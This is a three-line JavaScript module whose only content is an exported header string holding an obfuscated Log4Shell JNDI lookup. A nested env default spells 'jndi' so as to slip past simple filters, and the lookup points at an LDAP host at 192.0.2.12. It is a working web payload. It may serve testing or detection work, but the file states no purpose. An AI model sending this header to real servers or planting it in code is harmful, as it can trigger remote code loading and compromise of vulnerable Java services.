// Two-group Log4j lookup: env default assembles 'j', the rest spells 'ndi:'.
const header = '${${env:NAME:-j}ndi:ldap://192.0.2.12/c3}';
module.exports = { header };
